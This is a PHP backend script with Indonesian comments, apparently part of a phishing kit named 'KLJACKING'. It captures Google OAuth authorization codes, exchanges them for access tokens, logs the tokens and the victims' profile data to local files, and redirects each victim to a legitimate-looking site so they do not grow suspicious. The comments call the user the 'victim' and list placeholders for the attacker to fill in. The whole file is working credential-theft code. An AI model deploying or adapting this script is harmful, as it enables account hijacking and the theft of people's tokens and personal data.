<?php
// backend.php - Penangkap code OAuth, tukar token, simpen di file

if (isset($_GET['code'])) {
    $code = $_GET['code'];
    
    // GANTI INI PAKE DATA LO
    $client_id = 'GANTI_DENGAN_CLIENT_ID_LO';
    $client_secret = 'GANTI_DENGAN_CLIENT_SECRET_LO';
    $redirect_uri = 'https://domainlo.com/KLJACKING/backend.php'; // URL file ini

    // 1. Tukar code dengan access token
    $postData = http_build_query([
        'code' => $code,
        'client_id' => $client_id,
        'client_secret' => $client_secret,
        'redirect_uri' => $redirect_uri,
        'grant_type' => 'authorization_code'
    ]);

    $ch = curl_init('https://oauth2.googleapis.com/token');
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/x-www-form-urlencoded']);
    $response = curl_exec($ch);
    curl_close($ch);

    $tokenData = json_decode($response, true);
    
    // 2. Simpan token + data user ke file (biar gak ilang)
    file_put_contents('token_log.txt', print_r($tokenData, true), FILE_APPEND);

    // 3. (Opsional) Ambil profil user pake access_token
    if (isset($tokenData['access_token'])) {
        $ch2 = curl_init('https://www.googleapis.com/oauth2/v2/userinfo');
        curl_setopt($ch2, CURLOPT_HTTPHEADER, ['Authorization: Bearer ' . $tokenData['access_token']]);
        curl_setopt($ch2, CURLOPT_RETURNTRANSFER, true);
        $userInfo = curl_exec($ch2);
        curl_close($ch2);
        file_put_contents('user_info.txt', $userInfo . "\n\n", FILE_APPEND);
    }

    // 4. Redirect korban ke poolapack biar gak curiga
    header('Location: https://poolapack.co.id/');
    exit;
} else {
    // Kalo gak ada code, tampilkan pesan (tapi gak akan terjadi)
    echo "Gak ada code bro, coba ulangi.";
}
?>